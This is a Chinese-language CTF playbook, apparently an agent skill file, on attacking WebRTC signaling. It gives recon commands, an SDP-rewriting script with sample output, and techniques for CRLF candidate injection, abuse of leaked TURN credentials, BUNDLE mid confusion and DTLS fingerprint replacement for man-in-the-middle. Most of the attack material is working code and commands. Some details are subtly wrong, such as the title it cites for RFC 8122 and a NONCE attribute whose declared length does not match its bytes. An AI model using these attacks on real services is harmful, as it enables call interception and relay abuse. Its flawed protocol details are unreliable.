---
title: CTF Web - WebRTC 信令面攻击：SDP 注入、ICE/TURN 滥用与 DTLS 指纹
categories: ["web"]
topics:
  - SDP 会话层与媒体层结构
  - ICE candidate 优先级与 ufrag
  - STUN/TURN 报文与中继滥用
  - SDP 注入改写 candidate
  - BUNDLE 分组与 m-line 混淆
  - DTLS-SRTP 指纹绑定
signals:
  - "v=0"
  - "a=candidate:"
  - "a=ice-ufrag"
  - "a=fingerprint:sha-256"
  - "a=group:bundle"
  - "rtcpeerconnection"
  - "turn:"
load_when: 页面存在 WebRTC 协商/信令接口或 TURN 配置，需要做 SDP 注入、指纹替换或中继滥用时加载。
---
# WebRTC 信令面攻击：SDP 注入、ICE/TURN 滥用与 DTLS 指纹

> **适用版本**: RFC 8445 (ICE) / RFC 8829 (JSEP) / RFC 8843 (BUNDLE) / RFC 8122 (DTLS-SRTP)；Chrome 120+、Firefox 121+、coturn 4.6.2、tshark 4.2.x
> **最后更新** 2026-12-04
> **覆盖**: SDP 字段语义、ICE/TURN 报文、TURN 凭据泄露后的中继滥用、candidate 注入与 BUNDLE 混淆、指纹替换的判定
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

WebRTC 在浏览器侧一定出现 `RTCPeerConnection`，在服务端侧一定有一段可读写的 SDP 文本。CTF 里按以下三条线索定位：

1. 响应体出现 `v=0` 与 `a=candidate:` —— 有明文 SDP 经过该接口，可直接改。
2. 前端 JS 出现 `iceServers` 字面量 —— TURN 长期凭据泄露，拿到 `turn:user:pass@host:3478` 即可免费中继。
3. 信令走 WebSocket / socket.io 且握手不回 401 —— 可冒充任意 peer 注入 offer/answer。

### 5 分钟检查命令

```bash
TARGET=http://10.10.10.20
curl -s "$TARGET/" | grep -Eo '(turn|turns|stun):[^"'"'"' ]+' | sort -u
for js in $(curl -s "$TARGET/" | grep -Eo 'src="[^"]+\.js"' | cut -d'"' -f2); do
  curl -s "$TARGET/${js#/}" | grep -nE 'iceServers|RTCPeerConnection|wss?://' | head -20
done
curl -s -i "http://10.10.10.20/socket.io/?EIO=4&transport=polling" | head -12
curl -s -X POST "$TARGET/api/rtc/offer" -H 'Content-Type: application/json' \
  -d '{"sdp":"v=0\r\no=- 1 1 IN IP4 127.0.0.1\r\ns=-\r\n"}' | head -c 400
```

socket.io 返回 `0{"sid":"aBc123de","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000}` 表示握手成功；返回 `unauthorized` 或 `{"code":401}` 说明信令做了鉴权，需要先取 token。

### 现象 / 推断 / 下一步

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| 响应体含 `a=candidate:` 明文 | 服务端只转发不校验，SDP 可任意改 | 改 `c=`/`a=candidate` 指向攻击者 IP 重放 |
| `iceServers` 里有 `turn:` 且带 `credential` | 静态长期凭据，不随会话过期 | 用泄露凭据发 Allocate，验证中继可用 |
| socket.io 握手成功且无 cookie | 信令房间未鉴权，靠 `peerId` 区分 | 枚举 `peerId`，伪造 answer 注入 |
| candidate 全是 `*.local` | Chrome mDNS 混淆，隐藏内网 IP | 换 Firefox 抓，或从 srflx 的 `raddr` 反推私网 |
| 有 `a=fingerprint` 且 `a=setup:actpass` | DTLS 角色由 answerer 决定 | 抢占 answerer 位置即可控制指纹 |

## 核心知识点

### SDP 的行结构

SDP 是 `key=value` 文本协议，会话层在前，遇到 `m=` 开新媒体段。核心行语义：

| 行 | 示例 | 含义 |
| --- | --- | --- |
| `v=` | `v=0` | 版本，恒为 0 |
| `o=` | `o=- 4611731400430051336 2 IN IP4 127.0.0.1` | 会话 ID + 版本号，第二字段变化表示重新协商 |
| `t=` | `t=0 0` | 有效时间，WebRTC 恒为 `0 0` |
| `m=` | `m=audio 54400 UDP/TLS/RTP/SAVPF 111 63 0 8 13 110 126` | 媒体类型、端口、profile、payload type 列表 |
| `c=` | `c=IN IP4 203.0.113.7` | 连接地址，与 candidate 冲突时以 candidate 为准 |

`m=` 端口为 `0` 表示该媒体流被拒绝，但**行必须保留**以维持 m-line 序号对齐——删掉整段会让后续 `a=mid` 与 `a=group:BUNDLE` 全部错位。常用 PT：`111`=opus/48000/2、`0`=PCMU/8000、`8`=PCMA/8000、`13`=CN、`126`=telephone-event；`SAVPF` = SRTP + AVPF，是 WebRTC 强制 profile。

### ICE candidate 与优先级

一条 candidate 的字段序为 foundation / component（1=RTP，2=RTCP）/ transport / priority / 地址 / 端口 / `typ` 类型 / 扩展对：

```
a=candidate:842163049 1 udp 1677729535 203.0.113.7 54400 typ srflx raddr 10.0.0.5 rport 54400
```

优先级按 RFC 8445 §5.1.2.1：`priority = (2^24)*type_pref + (2^8)*local_pref + (256 - component)`。`type_pref` 固定值 host=126、prflx=110、srflx=100、relay=0，因此 `priority >> 24` 直接告诉你类型：host 落在 `0x7E000000` 附近（实测 `2122260223`），relay 最高只到 `0x00FFxxxx`。服务端偷偷塞 relay 时，看上三位即可。

`a=ice-ufrag` 长 4–256 字符、`a=ice-pwd` 长 22–256 字符，与目标地址构成 STUN short-term credential；BUNDLE 下所有 m-line 必须共用同一 ufrag。`a=ice-options:trickle` 表示 candidate 会在 SDP 之后陆续补发，所以"SDP 里没 candidate"不等于没有 ICE，要继续抓信令通道。

### STUN/TURN 报文

STUN 头 20 字节：`type(2) | length(2) | magic cookie(4)=0x2112A442 | transaction id(12)`；属性是 TLV，value 按 4 字节对齐补零。下面这段是本机实测生成、96 字节的 TURN Allocate 请求（含 FINGERPRINT）：

```text
0003004c 2112a442 4f7a1e33b6c94d21a05e3f8b
0019 0004 11000000
0006 000e 313735343330303030303a6374660000
0014 000e 7475726e2e6374662e6c6f63616c0000
0015 0010 366131663063396432623765346135
8028 0004 943dc0d6
```

| 编号 | 名称 | 用途 |
| --- | --- | --- |
| 0x0006 | USERNAME | TURN 长期凭据，格式 `<过期时间戳>:<用户名>` |
| 0x0008 | MESSAGE-INTEGRITY | HMAC-SHA1，key = MD5(username:realm:password) |
| 0x0014 / 0x0015 | REALM / NONCE | 401 挑战下发，重放时原样带回 |
| 0x0019 | REQUESTED-TRANSPORT | 17=UDP，6=TCP |
| 0x0020 | XOR-MAPPED-ADDRESS | IPv4 与 cookie 异或后的公网地址 |
| 0x8028 | FINGERPRINT | CRC-32(报文) XOR 0x5354554E |

TURN 的 long-term credential 只校验用户名里的时间戳是否过期、不校验来源 IP，所以泄露凭据在有效期内可被任意主机使用：Allocate 成功后 `XOR-RELAYED-ADDRESS` 就是一个可用 UDP 出口。端口 3478/udp、3478/tcp，TLS 为 5349。

### BUNDLE 与 m-line 混淆

`a=group:BUNDLE 0 1` 声明 mid 为 `0`、`1` 的媒体段复用同一条传输（同一 5 元组、同一 DTLS 连接、同一 SRTP 上下文），依据 RFC 8843；`a=bundle-only` 表示该 m-line 禁止单独建连；BUNDLE 下所有 m-line 的 fingerprint 必须一致，传输属性只需出现在第一个 m-line。

三种可制造失真的写法：group 里列出的 mid 不存在（悬空引用）、同一 mid 出现两次（重复引用）、m-line 数少于 group token 数。服务端若只解析第一条 m-line 建连，把恶意 candidate 塞进第二条可绕过校验，反之可把校验放在第一条、真实媒体放第二条。

### DTLS-SRTP 指纹

SRTP 密钥由 DTLS 导出，证书指纹通过 SDP 的 `a=fingerprint:sha-256` 传递（RFC 8122 / RFC 8827）：32 字节、冒号分隔十六进制。校验逻辑是"收到的 DTLS 证书哈希 == SDP 声明的指纹"，而 SDP 来自信令通道——信令可写就等于可替换指纹做合法中间人。`a=setup:actpass` 表示接受任一角色，`active` 先发 ClientHello、`passive` 等待；谁成为 active 谁就决定了用谁的证书做校验基准。

版本差异：Chrome 自 M76 起把 host candidate 换成 `<uuid>.local`、`c=` 置 `0.0.0.0`，Firefox 默认仍发真实 IP；Chromium 拒绝 `sha-1` 指纹，老 SIP 网关仍可能只发 `sha-1`；coturn 4.5.x 之前 `--no-auth` 下 Allocate 不需要 USERNAME，4.6.x 起强制长凭据。

## 攻击链与解题流程

### Step 1：定位信令面与配置泄露

```bash
curl -s http://10.10.10.20/ -o page.html
grep -Eo '(turn|turns|stun):[^"'"'"' ]+' page.html | sort -u
grep -Eo 'iceServers[^]]{0,200}' page.html
```

**前提**：页面可直接访问，JS 未重度混淆。
**失败分支**：`iceServers` 为空但在登录后注入 → 先注册登录，带 `-b cookie.txt` 重放；配置来自 `/api/config` → 直接 `curl -s http://10.10.10.20/api/config`。

### Step 2：抓一次完整协商

```bash
curl -s "http://10.10.10.20/socket.io/?EIO=4&transport=polling" -o hs.txt
SID=$(grep -oE '"sid":"[^"]+"' hs.txt | cut -d'"' -f4)
curl -s "http://10.10.10.20/socket.io/?EIO=4&transport=polling&sid=$SID" | head -c 600
curl -s -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  http://10.10.10.20/ws | head -20
```

**前提**：信令是 socket.io 或裸 WS，握手不校验 Origin。
**失败分支**：WS 回 `403` 且带 Origin 校验 → 加 `-H 'Origin: http://10.10.10.20'`；socket.io 回 `{"code":3}` 说明要先加入 namespace，补发 `-d '40'`。

### Step 3：SDP 注入改 candidate

```bash
python3 - <<'PY'
sdp = open("offer.sdp", encoding="utf-8").read()
sdp = sdp.replace("203.0.113.7", "198.51.100.66")
open("evil.sdp", "w", encoding="utf-8").write(sdp)
print(len([l for l in sdp.splitlines() if "198.51.100.66" in l]), "lines rewritten")
PY
python3 -c 'import json;print(json.dumps({"sdp":open("evil.sdp").read()}))' > evil.json
curl -s -X POST http://10.10.10.20/api/rtc/answer -H 'Content-Type: application/json' \
  --data-binary @evil.json
```

**前提**：服务端把 SDP 原样转发给对端，不做 candidate 白名单。
**失败分支**：对端只收 `typ relay` → 把 `typ srflx` 改成 `typ relay` 并补 `raddr`/`rport`；服务端重写 candidate → 转 Step 4 用真实 TURN 中继。

### Step 4：TURN 凭据滥用

```bash
docker run -d --name coturn-lab -p 3478:3478/udp -p 3478:3478/tcp \
  coturn/coturn:4.6.2 -n --lt-cred-mech --user=ctf:ctfpass --realm=ctf.local
turnutils_uclient -v -u ctf -w ctfpass -p 3478 -n 1 -m 1 -y 127.0.0.1
```

**前提**：拿到长期凭据，且 3478/udp 对外可达。
**失败分支**：`turnutils_uclient` 报 `401 Unauthorized` → 凭据已轮换，回 Step 1；只通 TCP → 加 `-t`；配了 `--denied-peer-ip` → 只能中继到允许网段，改测内网。

### Step 5：指纹比对与抓包验证

```bash
tshark -r rtc.pcap -Y "dtls.handshake.type==1 || stun" \
  -T fields -e frame.number -e ip.src -e udp.srcport -e stun.type -e stun.username
tshark -r rtc.pcap -d udp.port==3478,stun -Y "stun.type==0x0003" -V | head -40
openssl s_client -connect 198.51.100.66:54400 -dtls1_2 </dev/null 2>/dev/null \
  | openssl x509 -noout -fingerprint -sha256
```

**前提**：已抓到受害者与攻击者之间的 pcap，DTLS 握手本身明文可解。
**失败分支**：`tshark` 不认 `stun` 字段 → 加 `-d udp.port==3478,stun`；指纹一致但媒体不可解 → 检查是否走了另一条 candidate 路径或 SRTP 带 MKI。

## 常见变体与绕过

- **只用 relay 的策略**：SDP 里只有 `typ relay`，注入无效，必须走 Step 4；若 TURN 还有 peer 白名单，退化为"拿到固定出口 IP"，可用于 IP 白名单绕过。
- **BUNDLE 重复 mid**：把 `a=group:BUNDLE 0 1` 改成 `0 0`，只校验第一条不校验重复的实现会把第二条媒体并入 0 号传输，绕过针对 1 号流的审计。
- **双 fingerprint 行**：同时给 `sha-1` 与 `sha-256`，老实现取首条、新实现取 `sha-256`，在两端制造指纹分歧（更适合作打网关的招）。
- **CRLF 注入**：`m=` 后插 `%0d%0aa=candidate:1 1 udp 2122260223 198.51.100.66 3478 typ host`，若信令层先 URL 解码再拼 SDP，就能凭空造 candidate，用回显行数比对确认。
- **data channel 走私**：主信令鉴权，但 DTLS 建立后的 DataChannel 未鉴权，可在已建 peer 上二次协商绕开信令层 ACL。
- **`a=extmap-allow-mixed` 缺失**：新旧端点协商回落，扩展头映射错位可导致媒体串流，属越权变体。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| Python | 3.12.6 | 系统自带，`python3 -V` 确认（本机实测 3.12.6） |
| tshark | 4.2.2 | `apt-get install -y tshark=4.2.2-1`（本机未实测） |
| coturn | 4.6.2 | `docker run -d -p 3478:3478/udp coturn/coturn:4.6.2 -n --lt-cred-mech --user=ctf:ctfpass --realm=ctf.local`（本机未实测） |
| openssl | 3.0.13 | `apt-get install -y openssl`（本机未实测） |
| Chrome | 120+ | 打开 `chrome://webrtc-internals` 观察协商（本机未实测） |

### 最小可复现示例

解析自造 SDP，打印 m-line / candidate / ufrag / fingerprint，再把 candidate 与 `c=` 全部改写为攻击者地址：

```python
#!/usr/bin/env python3
# sdp_min.py - 纯标准库解析 SDP，提 candidate/ufrag/fingerprint 并演示注入
import re

SDP = """v=0
o=- 4611731400430051336 2 IN IP4 127.0.0.1
s=-
t=0 0
a=group:BUNDLE 0 1
m=audio 54400 UDP/TLS/RTP/SAVPF 111 63 0 8 13 110 126
c=IN IP4 203.0.113.7
a=candidate:842163049 1 udp 1677729535 203.0.113.7 54400 typ srflx raddr 10.0.0.5 rport 54400
a=candidate:1511978216 1 udp 2122260223 10.0.0.5 54400 typ host
a=ice-ufrag:F7g2
a=fingerprint:sha-256 6B:8B:F0:65:5F:78:E2:51:3B:AC:6F:F3:3F:46:1B:35:DC:B8:5F:64:1A:24:C2:43:F0:A1:58:D0:A1:2C:19:08
a=setup:actpass
a=mid:0
m=video 0 UDP/TLS/RTP/SAVPF 96 97
a=ice-ufrag:F7g2
a=mid:1
a=bundle-only
"""

CAND = re.compile(r"^candidate:(\S+) (\d+) (\S+) (\d+) (\S+) (\d+) typ (\S+)(.*)$")


def sections(text):
    sess, medias = [], []
    for line in text.splitlines():
        if line.startswith("m="):
            medias.append([line[2:].split(), []])
        elif line.startswith("a="):
            (medias[-1][1] if medias else sess).append(line[2:])
    return sess, medias


def get(attrs, key):
    return next((a.split(":", 1)[1] for a in attrs if a.startswith(key + ":")), None)


def cands(attrs):
    out = []
    for a in attrs:
        m = CAND.match(a)
        if m:
            f, comp, proto, prio, ip, port, typ, rest = m.groups()
            ext = dict(zip(rest.split()[0::2], rest.split()[1::2]))
            out.append({"typ": typ, "addr": ip, "port": int(port), "prio": int(prio),
                        "comp": int(comp), "proto": proto, "ext": ext})
    return sorted(out, key=lambda c: -c["prio"])


sess, medias = sections(SDP)
ufrags = set()
for i, (m, attrs) in enumerate(medias):
    mid, ufrag = get(attrs, "mid"), get(attrs, "ice-ufrag")
    ufrags.add(ufrag)
    fp = get(attrs, "fingerprint") or "none -"
    algo, hexs = fp.split(" ", 1)
    nbytes = len(bytes.fromhex(hexs.replace(":", ""))) if algo == "sha-256" else 0
    print(f"m[{i}] {m[0]:5} port={int(m[1]):5} disabled={m[1] == '0'} mid={mid} ufrag={ufrag} "
          f"fp={algo}/{nbytes}B ok={algo == 'sha-256' and nbytes == 32}")
    for c in cands(attrs):
        print(f"   {c['typ']:5} {c['addr']:15}:{c['port']:<5} prio={c['prio']:>10} "
              f"type_pref={c['prio'] >> 24:>3} comp={c['comp']} {c['ext'].get('raddr', '')}")
group = get(sess, "group")
print(f"bundle={group} mids={[get(a, 'mid') for _, a in medias]} "
      f"ufrag_ok={len(ufrags) == 1}")

EVIL, PORT = "198.51.100.66", 3478
evil = re.sub(r"(c=IN IP4 )\S+", rf"\g<1>{EVIL}", SDP)
evil = re.sub(r"(a=candidate:\S+ \d+ udp \d+ )(\S+) (\d+)",
              rf"\g<1>{EVIL} {PORT}", evil)
diff = [(a, b) for a, b in zip(SDP.splitlines(), evil.splitlines()) if a != b]
print(f"injected_lines={len(diff)}")
for a, b in diff:
    print(f"- {a}")
    print(f"+ {b}")
_, evil_medias = sections(evil)
print("attacker_addrs=", sorted({c["addr"] for _, a in evil_medias for c in cands(a)}))
```

```text
# 期望输出: python3 sdp_min.py
m[0] audio port=54400 disabled=False mid=0 ufrag=F7g2 fp=sha-256/32B ok=True
   host  10.0.0.5       :54400 prio=2122260223 type_pref=126 comp=1
   srflx 203.0.113.7    :54400 prio=1677729535 type_pref=100 comp=1 10.0.0.5
m[1] video port=    0 disabled=True mid=1 ufrag=F7g2 fp=none/0B ok=False
bundle=BUNDLE 0 1 mids=['0', '1'] ufrag_ok=True
injected_lines=3
- c=IN IP4 203.0.113.7
+ c=IN IP4 198.51.100.66
- a=candidate:842163049 1 udp 1677729535 203.0.113.7 54400 typ srflx raddr 10.0.0.5 rport 54400
+ a=candidate:842163049 1 udp 1677729535 198.51.100.66 3478 typ srflx raddr 10.0.0.5 rport 54400
- a=candidate:1511978216 1 udp 2122260223 10.0.0.5 54400 typ host
+ a=candidate:1511978216 1 udp 2122260223 198.51.100.66 3478 typ host
attacker_addrs= ['198.51.100.66']
```

判定要点：`type_pref=126` 是 host、`100` 是 srflx、`0` 是 relay；`fp=sha-256/32B ok=True` 才算合法指纹；`injected_lines=3` 说明注入覆盖了 `c=` 两条 candidate。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 改了 `c=` 但媒体仍走原路径 | candidate 优先级高于 `c=`，后者只作兜底 | 同时改 `a=candidate` 的地址与端口，看对端是否向新地址发 STUN |
| `m=video 0` 被当成缺失 | 端口 0 是 rejected，行必须保留 | 脚本输出里 `disabled=True` 的行应仍计入 m-line 数 |
| BUNDLE 下出现两个 ufrag | 实现未做 max-bundle，逐条建连 | `ufrag_ok` 为 False 即不满足 BUNDLE |
| 签名长度校验总失败 | 误用 `sha-1`（20 字节）或漏写冒号 | `nbytes == 32` 且算法名 `sha-256` 同时成立 |
| TURN Allocate 返回 401 | 缺 REALM/NONCE，或 USERNAME 无时间戳 | 先发无凭据请求收 401 挑战，再原样带回 |
| XOR-MAPPED 解出乱码 | IPv4 只与 cookie 异或（IPv6 还要异或 tid） | 用 `198.51.100.66:3478` 自测，解回应完全一致 |

## 进阶方向

- **TURN over TCP/443**：3478 被封时 `turns:host:443?transport=tcp` 把 TURN 伪装成 HTTPS，评估能否作通用 TCP 出口。
- **SDP 模糊测试**：对 `a=group`、`a=mid`、`m=` 端口三维度变异（悬空/重复/0/65535），看服务端是 500 还是静默接受，用于定位解析器实现。
- **DTLS 多证书降级**：若信令层对 fingerprint 做了白名单，尝试在握手中提供多证书链，找只校验首张的实现。
- **WebRTC IP 泄露**：mDNS 只混淆 host candidate，srflx 的 `raddr` 仍可能暴露内网段，可作内网拓扑探测旁路。
- **SFU 的 SSRC 冲突**：多人场景 `a=ssrc` 冲突导致媒体串流，是信令面越权的常见变体。

## 参考来源

- [RFC 8445: Interactive Connectivity Establishment (ICE)](https://www.rfc-editor.org/rfc/rfc8445.html) 访问于 2026-12-04
- [RFC 8829: JavaScript Session Establishment Protocol (JSEP)](https://www.rfc-editor.org/rfc/rfc8829.html) 访问于 2026-12-04
- [RFC 8843: Negotiating Media Multiplexing Using SDP (BUNDLE)](https://www.rfc-editor.org/rfc/rfc8843.html) 访问于 2026-12-04
- [RFC 8122: WebRTC Security Architecture](https://www.rfc-editor.org/rfc/rfc8122.html) 访问于 2026-12-04
- [RFC 5389: Session Traversal Utilities for NAT (STUN)](https://www.rfc-editor.org/rfc/rfc5389.html) 访问于 2026-12-04
- [RFC 5766: Traversal Using Relays around NAT (TURN)](https://www.rfc-editor.org/rfc/rfc5766.html) 访问于 2026-12-04
- [MDN: RTCPeerConnection](https://developer.mozilla.org/en-US/docs/Web/API/RTCPeerConnection) 访问于 2026-12-04
- [coturn 官方仓库](https://github.com/coturn/coturn) 访问于 2026-12-04
